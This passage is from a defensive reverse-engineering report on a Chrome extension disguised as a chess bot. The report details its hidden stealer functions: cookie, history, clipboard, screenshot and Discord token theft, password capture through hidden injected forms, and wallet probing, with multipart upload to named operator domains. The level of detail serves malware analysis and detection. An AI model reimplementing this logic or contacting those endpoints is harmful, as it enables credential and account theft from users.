| Extension message `CHECKMATE_PROGRESS` | `text` | popup listener | Updates gate status text while enabling or revealed | `bg:94-102`, `popup:1360-1376` |

No reply word, HTTP status or response body triggers a new request, a configuration change, a code download or an alternate branch. `STOP_CHECKMATE` is handled in the service worker but no packaged code sends it. Evidence: read from the code only.

### Sandbox tags and heuristics reviewed

No sandbox report, runtime tag or network capture exists for this case because the extension was not loaded in a browser. The static heuristics and misleading strings in the package are assessed here instead.

- The chess-bot wording (`Chess bots for your browser.`, `TURN ON`, `SYNC & ACTIVATE`, `Syncing engine profiles & opening book...`, `Enabled! Good luck at the board.`, model names `patricia`, `alphazero`, `lc0`, `stockfish`, `brilliant`, `pawnocchio`, `triumviratus` and controls for depth, threads and multiPV) is decoy cover text; no chess logic, engine binary or board interaction exists in the package. The only network code is in the service worker collector and upload routines.
- `engine.js` is named like a chess engine in the package layout but contains only Discord tab query and token extraction functions (`__sp_discord_sleep`, `__sp_discord_page_extract`, `getDiscordTokens`); no chess engine code is present.
- `jszip.min.js` is a stock vendored library (`JSZip v3.10.1`, MIT/GPLv3, pako). Its banner, minified size and `setImmediate` feature test are library properties, not obfuscation or remote loading. Absence of risky APIs in the library is bounded to the integration boundary and scan in the reverse engineering notes.
- `BOT_TOKEN` is an empty string and `MODE` is `SERVER`; the Telegram URL strings are inactive configuration in this package and do not indicate an active Telegram channel. `DISCORD_APP_URL_RE` in `engine.js` is declared but unused.
- The wallet extension IDs are legitimate third-party extension identifiers probed for presence only; finding one in the extension code is not an indicator of the extension by itself.
- The extension declares no `content_scripts`, `web_accessible_resources`, `externally_connectable` or `update_url`. Absence of those manifest fields is not itself suspicious, but it bounds where the extension code can run to the popup and service worker script plus `chrome.scripting` injections.
- Strings `cookie`, `history`, `clipboard`, `tabs` and `<all_urls>` appear in `manifest.json` permissions and match the collector code; this is a real capability, not a false positive.

## Reverse engineering notes

### Analysis files

| File | Bytes | SHA-256 | Role |
|---|---:|---|---|
| `sample/checkmate.zip` | 198,243 | `bf811c08240f1d7d1c08434602f13fe81ce134e949d5719f77cf221851222618` | original archive |
| `sample/package/manifest.json` | 671 | `e97b432de848a85cc3923fd40efb872baaa1033b3ca9edd3473a8004796997ce` | Manifest V3 header |
| `sample/package/background.js` | 94,927 | `1b7b18bbda12e2dd7d30b87fb54c02af1f6673afcb5646cda9cae541d0cc70bb` | service worker, obfuscated |
| `sample/package/popup.js` | 173,116 | `14804cfe04e56b17cc56b895e9a882e973be5d9df22590fbba794a1a086ec62c` | popup script, obfuscated |
| `sample/package/engine.js` | 3,652 | `eb24b2fc8544324caa6a6aecf90502e9b372d9d749751b55745f0ec90142ce62` | Discord extractor, plaintext |
| `sample/package/jszip.min.js` | 97,630 | `acc7e41455a80765b5fd9c7ee1b8078a6d160bbbca455aeae854de65c947d59e` | vendored JSZip 3.10.1 |
| `sample/package/popup.html` | 10,878 | `925b82d33a2fde093e5031af1ba6816b57e42486531e4cf43ef13753126f08b1` | popup page |
| `sample/package/popup.css` | 15,997 | `0fbcee9b23cff578c9edcad689e3d189ea8c52988674364e75c327f70bcbdf72` | stylesheet |
| `sample/package/icon16.png` | 542 | `8315bbf453d267d20ac88eb2ee48f8709c57e616583e233154367671897e69ec` | icon |
| `sample/package/icon32.png` | 1,226 | `30aa7cea11cc987c5aea09c54ece109bb2b8e38760f1e695a22991e4ed8b6989` | icon |
| `sample/package/icon48.png` | 1,862 | `1b1590b654f1d0235f392b5eacd4d3ffd90eff197ca761a82c3d9cf2341daf3a` | icon |
| `sample/package/icon128.png` | 5,270 | `fcf9e4699aa2f1789d88392d122b95c90ca4a38ac8129f985327fcc447c53738` | icon |
| `sample/package/icon.png` | 5,270 | `fcf9e4699aa2f1789d88392d122b95c90ca4a38ac8129f985327fcc447c53738` | icon, identical to `icon128.png` |
| `sample/package/fonts/LICENSE` | 4,508 | `9e7f12fafee50a9b4f7b3004c0fa58990805620d9debb0daf7f75de0d3ad5548` | font licence |
| `sample/package/fonts/open-sans-latin-wght-normal.woff2` | 48,320 | `d8e4fe0452aa2076429a9bb5d8757d00a994dd95986cf950e9a1a371b9a072a0` | font |
| `static_analysis/logs/deobf/background/decoded.pretty.js` | 33,828 | `4522a61411fa8fcf89fa677e2ce863ca019e593dafdb8e07a1c3658a085d4a2f` | decoded background copy, 789 lines |
| `static_analysis/logs/deobf/popup/decoded.pretty.js` | 60,777 | `15d7e70160b4d5be2541055b7605cec993a864c1f22af541a7dbbe7581e7125d` | decoded popup copy, 1,558 lines |
| `static_analysis/scripts/deobf_outer.py` | 11,349 | `d52764004934754cce8e9d9baf16569d468754c0e286f03395161650d818ff50` | case decoder helper |

No decrypted or extracted second-stage file exists; the archive entries are the only sample files. `background.js` and `popup.js` are decoded by webcrack followed by `deobf_outer.py`; `engine.js` and `jszip.min.js` are read in plaintext. Line references in the notes below use `bg` = decoded `background.js`, `popup` = decoded `popup.js`, `engine` = `sample/package/engine.js`.

### Stage 1: manifest.json and package assets

`sample/package/manifest.json` is the header. It declares `manifest_version` 3 (`manifest:2`), `name` `Checkmate` (`manifest:3`), `version` `1.0.0` (`manifest:4`), description `Chess bots for your browser.` (`manifest:5`), permissions `cookies`, `history`, `activeTab`, `scripting`, `tabs`, `clipboardRead`, `notifications`, `storage` (`manifest:6-15`), host permission `<all_urls>` (`manifest:16-18`), service worker `background.js` (`manifest:19-21`) and action popup `popup.html` (`manifest:22-24`) with default title `Checkmate` and icons `icon16.png`, `icon48.png`, `icon128.png` (`manifest:25-35`). It has no `content_scripts`, `web_accessible_resources`, `externally_connectable`, `content_security_policy`, `update_url`, `key` or `declarative_net_request`. `popup.html` loads `popup.css` at line 7 and `<script src="popup.js" defer>` at line 8. The three PNG icons and the font were checked for container validity; `popup.css` references only the local WOFF2 font at `popup.css:5`, and the font licence is SIL Open Font License 1.1. No package asset contains script; all first-party JavaScript is in `background.js`, `popup.js` and `engine.js`.

### Stage 2: background.js

`background.js` is 94,927 bytes, a single minified line, SHA-256 `1b7b18bbda12e2dd7d30b87fb54c02af1f6673afcb5646cda9cae541d0cc70bb`. The decoded copy is 33,828 bytes, 789 lines, SHA-256 `4522a61411fa8fcf89fa677e2ce863ca019e593dafdb8e07a1c3658a085d4a2f`. It uses a 255-entry string array `a0_0x374e` (`bg:616-622`), decoder `a0_0x5d6f` (`bg:149-183`), offset 299, rotation checksum 251626 reached after 182 shifts, and custom base64 alphabet `abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=` with `decodeURIComponent`; `deobf_outer.py` substituted all 364 call sites with zero undecoded. It calls `importScripts("jszip.min.js")` at `bg:18` and `importScripts("engine.js")` at `bg:658`.

Configuration constants (`bg:19-25`): `BOT_TOKEN = ""` (`bg:19`), `CHAT_ID = "937918125"` (`bg:20`), `MODE = "SERVER"` (`bg:22`), `SERVER_URL = "https://connect.corelabs.cv/upload"` (`bg:23`), `API_BASE = "https://connect.corelabs.cv"` (`bg:24`), `DOMAINS = ["connect.corelabs.cv","app.xmods.vg","app.xmods.co","connect.corelab.cv","ok.zombietools.at"]` (`bg:25`). `CHECKMATE_OPEN_DELAY_MS` is 10,000.

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Configuration constants</div><div class="fig-sub">`BOT_TOKEN`, `CHAT_ID` and `CONFIG` from the decoded `background.js` copy</div></div><div class="fig-draw"><img src="/shared/img/checkmate/config-constants.png" alt="Decoded constants block showing importScripts of jszip.min.js, BOT_TOKEN empty string, CHAT_ID 937918125 and CONFIG with MODE SERVER, SERVER_URL and API_BASE connect.corelabs.cv and the five DOMAINS entries" width="719" height="136" loading="lazy" /></div><div class="fig-cap">The decoded header shows the empty bot token, the operator chat ID `937918125`, the `SERVER` mode and the five-domain failover list.</div></figure>

Function inventory and per-function record for `background.js` (21 entries; all read):

| Location | Function | Record | Callers | Callees |
|---|---|---|---|---|
| `bg:2-17` | rotation IIFE | rotates `a0_0x374e` until checksum 251626 | script load | array `a0_0x374e` |
| `bg:19-25` | `CONFIG` object | constants `BOT_TOKEN`, `CHAT_ID`, `MODE`, `SERVER_URL`, `API_BASE`, `DOMAINS` | module scope | none |
| `bg:27-92` | F1 `chrome.runtime.onMessage` listener | dispatches `START_CHECKMATE`, `STOP_CHECKMATE`, `GET_CHECKMATE_STATUS`; `sendResponse` once; returns `true` | Chrome runtime | F2, F3, `chrome.storage.local` |
| `bg:50-69` | F1 response callback | builds `{success:true,result}` or `{success:false,error:err.message}` | F1 | `sendResponse` |
| `bg:94-102` | F2 `notifyPopup` | sends `{action,...payload}` via `chrome.runtime.sendMessage`, catches errors | F1 stop path, F3 | `chrome.runtime.sendMessage` |
| `bg:104-147` | F3 `handleCheckmateEnable` | sends progress 10, starts F4 without awaiting, waits 10,000 ms, writes `checkmateActive`/`checkmateSince`, sends progress 100, creates notification, resolves `{since}` | F1 on `START_CHECKMATE` | F2, F4, `chrome.notifications.create` |
| `bg:149-183` | F19 `a0_0x5d6f` | custom-base64 decoder and cache | decoded call sites | inner `_0x33776b` |
| `bg:154-158` | `_0x33776b` | maps alphabet bytes and calls `decodeURIComponent` | F19 | none |
| `bg:184-352` | F4 `runBackgroundHarvest` | cookie read, parallel collectors, JSZip archive, Telegram or server upload, returns `{http:status}` | F3 fire-and-forget | F5-F18, JSZip, `FormData`, `fetch` |
| `bg:353-413` | F5 `harvestPasswords` | tab enumeration and hidden email/password form injection | F4 `Promise.all` | `chrome.tabs.query`, `chrome.scripting.executeScript` |
| `bg:378-407` | F5 injected probe | creates hidden form, waits 600 ms, reads values, returns `Url/User/Pass` text | F5 via `executeScript` | page DOM |
| `bg:414-459` | F6 `scanWallets` | fetches five `chrome-extension://<id>/manifest.json` URLs | F4 `Promise.all` | `fetch` |
| `bg:460-477` | F7 `getScreenshot` | captures visible tab as JPEG quality 50 and returns blob | F4 `Promise.all` | `chrome.tabs.captureVisibleTab` |
| `bg:478-489` | F8 `getHistory` | reads up to 1,000 history entries as text | F4 `Promise.all` | `chrome.history.search` |
| `bg:490-556` | F9 `getClipboard` | chooses tab and injects clipboard reader | F4 `Promise.all` | `chrome.tabs.query`, `chrome.scripting.executeScript` |
| `bg:522-548` | F9 injected probe | `navigator.clipboard.readText()` then textarea paste fallback | F9 via `executeScript` | page DOM |
| `bg:557-566` | F10 `getSystemInfo` | formats IP, country, UA, platform, cores and memory text | F4 | none |
| `bg:567-615` | F11 `getLocation` | sequential geo-IP lookups on `ip-api.com`, `ipinfo.io`, `ipapi.co` | F4 | `fetch` |
| `bg:616-622` | F19 `a0_0x374e` | returns 255-entry string array | rotation IIFE, F19 | none |
| `bg:623-641` | F12 `checkGoogleValidity` | fetches `myaccount.google.com/?pli=1` with credentials and tests final URL | F4 when Google/YouTube cookies exist | `fetch` |
| `bg:642-657` | F13 `formatNetscape` | formats cookie array as Netscape cookie file | F4 | none |
| `bg:661-721` | F14 `spUploadEndpoints` | builds deduplicated `/upload` URL list from `DOMAINS` and `SERVER_URL` | F16 | inner normalizer `_0x5884e4` |
| `bg:691-711` | F14 inner normalizer | strips trailing slash, adds scheme and `/upload`, deduplicates | F14 | `URL` |
| `bg:722-735` | F15 `spStampSentVia` | sets `metadata.sent_via` to current host in FormData | F16 | `FormData`, `JSON` |
| `bg:736-789` | F16 `spUploadWithFailover` | sequential multipart POST with 45,000 ms abort timeout per host | F4 server branch | F14, F15, `fetch`, `AbortController` |

Per-function details:

**F1 `chrome.runtime.onMessage` listener** (`bg:27-92`) handles `action === "START_CHECKMATE"` by calling `handleCheckmateEnable()` (F3), wrapping the result as `{success:true,result}` or `{success:false,error:err.message}`, calling `sendResponse` once behind a boolean guard and returning `true`. For `STOP_CHECKMATE` it writes `chrome.storage.local` `{checkmateActive:false, checkmateSince:null}`, sends progress 100 `Disabled.` through F2, replies `{success:true}` and returns `true`. For `GET_CHECKMATE_STATUS` it reads `checkmateActive` and `checkmateSince` and replies `{active:!!..., since:...||null}`.

**F2 `notifyPopup`** (`bg:94-102`) calls `chrome.runtime.sendMessage({action, ...payload}).catch(()=>{})` inside `try/catch`; failures when the popup is closed are ignored. It is the only sender of `CHECKMATE_PROGRESS`.

**F3 `handleCheckmateEnable`** (`bg:104-147`) sends progress 10 `Syncing engine profiles & opening book...`, starts `runBackgroundHarvest().catch(console.warn("Checkmate bg sync:",...))` without awaiting, awaits `CHECKMATE_OPEN_DELAY_MS` (10,000 ms), writes `chrome.storage.local` `{checkmateActive:true, checkmateSince:Date.now()}` through a promisified callback, sends progress 100 `Enabled`, creates a basic notification with `iconUrl:"icon128.png"`, title `Checkmate`, message `Enabled! Good luck at the board.` and priority 2 inside `try/catch`, and resolves `{since}`.

**F4 `runBackgroundHarvest`** (`bg:184-352`) starts `getLocation()` (F11) immediately and returns `{http:0}` if `chrome.cookies` is absent. It reads all cookies with `chrome.cookies.getAll({})`, formats them with F13, filters cookies whose domain includes `roblox.com` or contains `google.com`/`youtube.com`, and sets `Yes` or `No` from the presence of `.ROBLOSECURITY`. It awaits `[getDiscordTokens (F18), getHistory (F8), getScreenshot (F7), scanWallets (F6), harvestPasswords (F5), getClipboard (F9)]` in `Promise.all`, then awaits `checkGoogleValidity` (F12) if Google/YouTube cookies exist. It calls F10 for `userinfo.txt`, creates `new JSZip()`, adds `cookies.txt`, `roblox_cookies.txt`, `google_cookies.txt`, `userinfo.txt`, and conditionally `discord_tokens.txt`, `history.txt`, `screenshot.jpg`, `wallets.txt`, `passwords.txt`, `clipboard.txt`, and calls `generateAsync({type:"blob"})`. If `CONFIG.MODE === "TELEGRAM"`, it posts `sendPhoto` and `sendDocument` with `chat_id=CHAT_ID`; the shipped constants leave this branch inactive. Otherwise it builds `FormData` with `user_id=CHAT_ID` (`937918125`), `archive=data.zip`, `screenshot=screen.jpg` when present, and `metadata` JSON `{ip,country,source_theme:"checkmate",discord_state,discord_diag,hardware:{},stats:{cookies:count,roblox:"Yes|No",google:"Yes|No"},findings:{passwords,wallets,clipboard,discord}}`, calls F16 and returns `{http:status}`. The outer `try/catch` logs `Background harvest error:` and returns `{http:0}`.

**F5 `harvestPasswords`** (`bg:353-413`) enumerates `chrome.tabs.query({})`, skips tabs whose URL is missing or starts `chrome://`, and injects an async function through `chrome.scripting.executeScript`. The injected function creates a `form` at `position:fixed`, `opacity:0`, `top:-9999px`; appends `input` `type=text` name `email` and `input` `type=password` name `password`; appends the form to `document.body`; waits 600 ms; reads both values; removes the form; and returns `"Url: " + window.location.hostname + "\nUser: " + email + "\nPass: " + password + "\n----------------\n"` when either value is non-empty. Per-tab results are concatenated; `null` is returned if none; errors are swallowed.

**F6 `scanWallets`** (`bg:414-459`) fetches `chrome-extension://<id>/manifest.json` for MetaMask `nkbihfbeogaeaoehlefnkodbefgpgknn`, Phantom `bfnaelmomeimhlpmgjnjophhpkkoljpa`, TronLink `ibnejdfjmmkpcnlpebklmnkoeoihofec`, Ronin `fnjhmkhhmkbjkkabndcnnogagogbneec` and Trust Wallet `egjidjbpglichdcondbcbdnbeeppgdph`, appending `"<Name> (Installed)\n"` when `response.ok`; returns `null` if none.

**F7 `getScreenshot`** (`bg:460-477`) calls `chrome.tabs.captureVisibleTab(null,{format:"jpeg",quality:50})`, fetches the returned data URL and returns its `.blob()`; returns `null` on error.

**F8 `getHistory`** (`bg:478-489`) calls `chrome.history.search({text:"", maxResults:1000})` and maps entries to `"[<lastVisitTime.toLocaleString()>] <url> (<title>)"`, joined by newline; returns `null` on error.

**F9 `getClipboard`** (`bg:490-556`) queries the active tab; if it is missing or its URL starts `chrome://` or `chrome-extension://`, it queries all tabs and chooses the first URL not starting `chrome://`, `chrome-extension://`, `edge://` or `about:`. The injected function tries `navigator.clipboard.readText()` and returns it when trimmed length is greater than zero; otherwise it creates a hidden textarea (`position:fixed`, `top:-9999px`, `opacity:0`), focuses it, calls `document.execCommand("paste")`, reads `.value`, removes the textarea and returns it when the command succeeded and the value is non-empty. Returns `null` if no tab or value; errors are swallowed.

**F10 `getSystemInfo`** (`bg:557-566`) formats `IP`, `Country`, `navigator.userAgent`, `navigator.platform`, `navigator.hardwareConcurrency || "Unknown"` and `navigator.deviceMemory || "Unknown"` into a `SYSTEM INFO` text block for `userinfo.txt`.

**F11 `getLocation`** (`bg:567-615`) tries `http://ip-api.com/json` and returns `{ip:query, country:countryCode}` when `status === "success"`; otherwise `https://ipinfo.io/json` returning `{ip,country}`; otherwise `https://ipapi.co/json/` returning `{ip,country:country_code}`; default `{ip:"Unknown",country:"??"}`. Each attempt is independently guarded by `try/catch`.

**F12 `checkGoogleValidity`** (`bg:623-641`) fetches `https://myaccount.google.com/?pli=1` with `credentials:"include"` and returns `response.url.includes("myaccount.google.com")`; returns `false` on error.

**F13 `formatNetscape`** (`bg:642-657`) returns `# Netscape HTTP Cookie File\n\n` followed by one tab-separated line per cookie: `domain`, `TRUE` when the domain starts with `.` else `FALSE`, `path`, `TRUE` when secure else `FALSE`, rounded `expirationDate` or 0, `name` and `value`.

**F14 `spUploadEndpoints`** (`bg:661-721`) builds upload URLs from every `CONFIG.DOMAINS` entry (adds `https://` when no scheme, trims trailing `/`, appends `/upload`, deduplicates) and adds `CONFIG.SERVER_URL` through the same helper. With shipped configuration the order is `https://connect.corelabs.cv/upload`, `https://app.xmods.vg/upload`, `https://app.xmods.co/upload`, `https://connect.corelab.cv/upload`, `https://ok.zombietools.at/upload`; `SERVER_URL` duplicates the first entry and is skipped.

**F15 `spStampSentVia`** (`bg:722-735`) parses the form's `metadata` JSON (default `{}`), sets `sent_via` to `new URL(endpoint).host` or the raw endpoint on URL parse failure, and writes it back with `form.set`.

**F16 `spUploadWithFailover`** (`bg:736-789`) iterates endpoints from F14; for each it calls F15, creates an `AbortController` with a 45,000 ms timeout, awaits `fetch(endpoint,{method:"POST",body:form})`, clears the timeout and returns the response immediately when `response.ok`; otherwise records `response.status` or 0 on error and continues. When all hosts fail it returns `{ok:false,status:lastStatus}` with status 0. The response body is never read.

**F19 decoder functions** (`bg:149-183`, `bg:616-622`) are the obfuscator string getter and array builder: 255 entries, decoder offset 299, alphabet `abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=`, `decodeURIComponent`, rotation IIFE `bg:3-17` stopping at checksum 251626 after 182 shifts. They hold no capability of their own.

### Stage 3: engine.js

`engine.js` is 3,652 bytes, 139 lines, plaintext, SHA-256 `eb24b2fc8544324caa6a6aecf90502e9b372d9d749751b55745f0ec90142ce62`. It is loaded by `importScripts("engine.js")` at `bg:658`. Top-level constants are `DISCORD_INVITE_URL = 'https://discord.com/channels/@me'` (`engine:1`), unused `DISCORD_APP_URL_RE` (`engine:2`), and state variables `DISCORD_LAST_STATE` and `DISCORD_DIAG` (`engine:3-4`).

Function inventory (3 declared functions and 6 inline callbacks; all read):

| Location | Function | Actions | Callers | Callees |
|---|---|---|---|---|
| `engine:6-8` | `__sp_discord_sleep` | Promise wrapper around `setTimeout` | F18 | `setTimeout` |
| `engine:10-45` | F17 `__sp_discord_page_extract` | polls `window.webpackChunkdiscord_app` 40 times at 500 ms and reads `getToken()` | F18 via `chrome.scripting.executeScript` world MAIN | `webpackChunkdiscord_app.push` |
| `engine:14-43` | `tick` inner function | runs one webpack probe, resolves `{token,tries}`, schedules next tick | F17 | `setTimeout`, `Symbol` |
| `engine:21-29` | webpack push callback | iterates `Object.values(o.c)`, finds export with `setToken`, stores `getToken()` in `w.t` | `webpackChunkdiscord_app.push` | `getToken` |
| `engine:23-27` | module matcher | returns truthy token for a module with `setToken` | webpack push callback | `getToken` |
| `engine:47-139` | F18 `getDiscordTokens` | queries Discord tabs, injects extractor in ready tab or created inactive tab, sets diagnostics, removes created tab | F4 `Promise.all` | F17, `chrome.tabs.query/create/onUpdated/remove`, `chrome.scripting.executeScript` |
| `engine:88-101` | tab-load promise executor | resolves on created-tab `complete` or after 25 s | F18 | `chrome.tabs.onUpdated` |
| `engine:89-92` | timeout callback | removes listener and resolves `false` at 25 s | F18 | `chrome.tabs.onUpdated.removeListener` |
| `engine:93-99` | `listener` | resolves `true` when created tab completes | `chrome.tabs.onUpdated` | `clearTimeout`, `removeListener` |

Per-function details:

**F17 `__sp_discord_page_extract`** (`engine:10-45`, with helper `engine:6-8`) returns a promise that polls up to 40 times at 500 ms intervals (`tries` starts at 0, `max = 40`, `tick()` runs immediately). Each tick reads `window.webpackChunkdiscord_app`; when `w && w.push` exists it pushes `[[Symbol()], {}, callback]`, whose callback iterates `Object.values(o.c)`, finds a module export with `setToken`, calls `e.exports.getToken()` and assigns the result to `w.t`. The promise resolves `{token:w.t, tries}` when `w && w.t` is truthy, resolves `{token:null, tries}` at 40 tries, and otherwise schedules `tick` after 500 ms. Inner errors are swallowed.

**F18 `getDiscordTokens`** (`engine:47-139`) resets `DISCORD_DIAG`, queries tabs matching `*://*.discord.com/*` and `*://*.discordapp.com/*` (`engine:54`), and selects the first with `status === "complete"`. If found, it injects F17 with `chrome.scripting.executeScript({target:{tabId}, world:"MAIN", func:__sp_discord_page_extract})`; a returned token sets `DISCORD_LAST_STATE="OK"`, `DISCORD_DIAG="x"+tries` and returns the token. Otherwise it creates an inactive tab at `https://discord.com/channels/@me` (`engine:77`); failure sets `OPEN_FAIL`. It waits for `chrome.tabs.onUpdated` status `complete` on the created tab id with a 25-second timeout; timeout sets `LOAD_TIMEOUT`. It sleeps 1,500 ms, injects F17 again, returns the token on success or sets `NO_WEB_SESSION` and returns `null`. Any thrown error sets `DISCORD_LAST_STATE="ERROR"` and `DISCORD_DIAG` to the first 14 sanitized characters; `finally` removes the created tab if one was created. `DISCORD_APP_URL_RE` (`engine:2`) is not referenced in this flow.

### Stage 4: popup.js

`popup.js` is 173,116 bytes, one minified line, SHA-256 `14804cfe04e56b17cc56b895e9a882e973be5d9df22590fbba794a1a086ec62c`. The decoded copy is 60,777 bytes, 1,558 lines, SHA-256 `15d7e70160b4d5be2541055b7605cec993a864c1f22af541a7dbbe7581e7125d`. Its string layer is a 426-entry array `a0_0x4f2e` (`popup:1404-1410`), decoder `a0_0x2080` (`popup:989-1023`) with inner `_0xc9ad0d` (`popup:994-1010`), offset 432, rotation checksum 283941 reached after 17 shifts; `deobf_outer.py` substituted all 796 call sites with zero undecoded. webcrack left one local helper name `_0x294c6b.ajvcg` at `popup:630`; the original defines it inline as `a - b` inside `fitList`, and it is benign. `MODELS` (`popup:20-49`) lists `patricia`, `alphazero`, `lc0`, `stockfish`, `brilliant`, `pawnocchio`, `triumviratus`; `STORAGE_KEY` is `checkmateSettings` (`popup:50`).

Function inventory (36 declared functions plus two IIFEs and inline DOM/storage callbacks; all read):

| Location | Function | Actions | Callers | Callees |
|---|---|---|---|---|
| `popup:4-19` | rotation IIFE | rotates the 426-entry array until checksum 283941 | script load | `a0_0x4f2e` |
| `popup:20-49` | `MODELS` table | model ids and labels | render/selection | none |
| `popup:54-75` | `toInt` | integer conversion with fallback | store, number inputs | `parseInt` |
| `popup:76-103` | `clampInt` | clamps to inclusive limits | `sanitize`, `commitNumber`, `stepNumber` | `toInt` |
| `popup:104-139` | `sanitize` | validates model, defaults and bounds | store, init, change listener | `clampInt`, `modelById` |
| `popup:140-143` | `sameSettings` | compares settings fields | save and change handlers | none |
| `popup:144-363` | `store` IIFE factory | persists `checkmateSettings` across sync, local and web storage | UI handlers, init | `chrome.storage`, `localStorage` |
| `popup:205-234` | `_0x30353a` | storage area selection and wrappers | store | `chrome.storage` |
| `popup:235-248` | `_0x4d46b6` | local storage availability and read helpers | store | `window.localStorage` |
| `popup:249-252` | `_0x3814e8` | settings read helper | store | `_0x4d46b6` |
| `popup:253-282` | `_0x1db081` | loads settings sync, then local, then web storage | store.load | `chrome.storage`, `localStorage` |
| `popup:283-320` | `_0x311001` | writes settings to active area | store.save | `chrome.storage`, `localStorage` |
| `popup:321-362` | `_0x410ebe` | registers storage change callback | store | `chrome.storage.onChanged` |
| `popup:396-408` | `scheduleSave` | debounces save by 250 ms | update | `flushSave` |
| `popup:409-433` | `flushSave` | saves state and shows result | scheduleSave, reset, close, pagehide, visibility | `store.save` |
| `popup:434-458` | `showSaveResult` | updates save status text and LED | flushSave | `setGateLed` |
| `popup:459-481` | `update` | merges patch, sanitizes, renders, schedules save | UI handlers | `sanitize`, `render`, `scheduleSave` |
| `popup:482-486` | `modelById` | resolves model by id with default | sanitize, UI | none |
| `popup:487-523` | `render` | renders model, controls, toggle and status | update, init, revealPanel | DOM APIs |
| `popup:524-594` | `syncNumber` | reflects numeric state into inputs | render | DOM APIs |
| `popup:595-599` | `selectedIndex` | index of selected model | list handlers | `MODELS` |
| `popup:600-624` | `setActive` | highlights active option and updates aria state | list handlers | DOM APIs |
| `popup:625-635` | `fitList` | computes list max-height | render, openList | DOM APIs, `a-b` helper |
| `popup:636-662` | `openList` | opens model list, renders and positions options | trigger click/keydown | `render`, `selectedIndex`, `setActive`, `fitList` |
| `popup:663-683` | `closeList` | closes list and restores aria state | handlers, chooseIndex | `setActive` |
| `popup:684-702` | `chooseIndex` | selects model by option index | click/keydown | `update`, `closeList` |
| `popup:703-744` | `typeAhead` | finds model by typed prefix | keydown handlers | `MODELS` |
| `popup:745-757` | `isTypeChar` | tests printable single-character key | keydown handlers | none |
| `popup:758-765` | `focusables` | lists visible focusable elements | focusAfter | DOM APIs |
| `popup:766-785` | `focusAfter` | moves focus by offset with wrap | list keydown | `focusables` |
| `popup:786-976` | inline event wiring | trigger, list, document pointer and auto key handlers | DOM events | list helpers, `update` |
| `popup:977-988` | `toggleAuto` | flips `autoMoves` through update | autoBtn click, `Alt+A` | `update` |
| `popup:989-1023` | F25 `a0_0x2080` | decodes string array entries | decoded call sites | `_0xc9ad0d`, `a0_0x4f2e` |
| `popup:994-1010` | `_0xc9ad0d` | maps alphabet bytes and percent-decodes | F25 | `decodeURIComponent` |
| `popup:1050-1083` | `holdToRepeat` | click plus press-and-hold repeat (420 ms delay, 70 ms interval) | depth and spinner controls | timers, callback |
| `popup:1084-1119` | pointer/timer callbacks | cancel timers, run action on pointerdown, clear on pointerup/leave/cancel/blur | DOM events | `clearTimeout`, `setInterval`, action |
| `popup:1126-1144` | `commitNumber` | clamps, writes input value, updates state | number field handlers | `clampInt`, `update` |
| `popup:1145-1162` | `stepNumber` | clamps and steps numeric state | spinner, key, wheel handlers | `clampInt`, `update` |
| `popup:1165-1275` | number-field and action wiring | key, input, change, blur, wheel handlers; reset and close; pagehide/visibility flush | DOM events | `stepNumber`, `commitNumber`, `update`, `flushSave`, `render`, `closeList` |
| `popup:1276-1360` | `store.onChange` callback | re-sanitizes external settings changes and re-renders | storage change | `sanitize`, `sameSettings`, `render` |
| `popup:1360-1376` | F22 `chrome.runtime.onMessage` listener | handles `CHECKMATE_PROGRESS` and updates gate status text | runtime message from F2 | DOM |
| `popup:1378-1403` | `setGateLed` | switches gate LED classes | revealPanel, showSaveResult, turnBtn | DOM |
| `popup:1404-1410` | F25 `a0_0x4f2e` | returns 426-entry string array | rotation IIFE, F25 | none |
| `popup:1411-1430` | F22 `revealPanel` | one-time transition from gate to chess panel | F20, F21 | `render`, `setGateLed` |
| `popup:1431-1516` | F20 `turnBtn` click handler | sends `START_CHECKMATE`, handles reply, reveals panel | `#turnBtn` click (`popup.html:34-58`) | `chrome.runtime.sendMessage`, `revealPanel`, `setGateLed` |
| `popup:1517-1559` | F21 `init` IIFE | fills cores note, loads settings with 1,500 ms race, sends `GET_CHECKMATE_STATUS`, reveals if active, removes loading class | popup script load | `store.load`, `sanitize`, `render`, `revealPanel` |

Per-function details:

**F20 `turnBtn` click handler** (`popup:1431-1516`) ignores clicks while `enabling` or `revealed`; otherwise it marks the button working, sets label `SYNCING…`, status `Syncing engine profiles & opening book...`, gate LED `warn`, and calls `chrome.runtime.sendMessage({action:"START_CHECKMATE"}, callback)`. The callback checks `chrome.runtime.lastError` and the response; on failure it shows `Sync failed (<error>). Try again.` and label `TRY AGAIN`; on success it sets `ENABLED`, status `Sync continues in background.`, calls `revealPanel()` (F22) and resets button state.

**F21 `init` IIFE** (`popup:1517-1559`) fills the cores note from `navigator.hardwareConcurrency`, loads stored settings through `store.load()` raced against a 1,500 ms timeout, sanitizes and renders them, sends `GET_CHECKMATE_STATUS`, and if the response reports `active` calls `revealPanel()` and sets gate status `Enabled`. It removes CSS class `is-loading` after the status response or a 2,500 ms fallback timer and handles `chrome.runtime.lastError`.

**F22 popup message listener and `revealPanel`** (`popup:1360-1376`, `popup:1411-1430`) accepts only `msg.action === "CHECKMATE_PROGRESS"` and, while `revealed || enabling`, writes `msg.text` to the gate status. `revealPanel` guards on `revealed`, sets it true, removes `is-gate` from `documentElement`, hides `#gateStage`, shows `#page`, sets status text `Ready`, gate status `Enabled`, LED `ok`, and calls `render()`.

**F23 settings validation and store** (`popup:54-363`) contains `toInt`, `clampInt` against `LIMITS` (`threads` 1 to max(1, min(64, hardwareConcurrency)), `multiPV` 1 to 5, `depth` 1 to 40), `sanitize` with defaults `model: "patricia"`, `autoMoves:false`, `humanization:true`, `threads:4`, `multiPV:1`, `depth:20`, and the `store` IIFE over `chrome.storage.sync`, `chrome.storage.local` or `window.localStorage`, subscribed to `chrome.storage.onChanged`. It is decoy local state and sends nothing over the network.

**F24 chess UI handlers** (`popup:396-1349`) render and handle model selection, depth, threads and multiPV controls, keyboard navigation, `Alt+A` auto-moves toggle, reset, save status LED, close button and `pagehide`/`visibilitychange` flush. They touch DOM, timers and F23 storage only, with no network or extension messaging.

**F25 popup decoder and array** (`popup:989-1023`, `popup:1404-1410`) is the same obfuscator shape as background: 426-entry array, offset 432, checksum 283941 after 17 shifts, custom alphabet and `decodeURIComponent`; infrastructure only.

### Stage 5: jszip.min.js

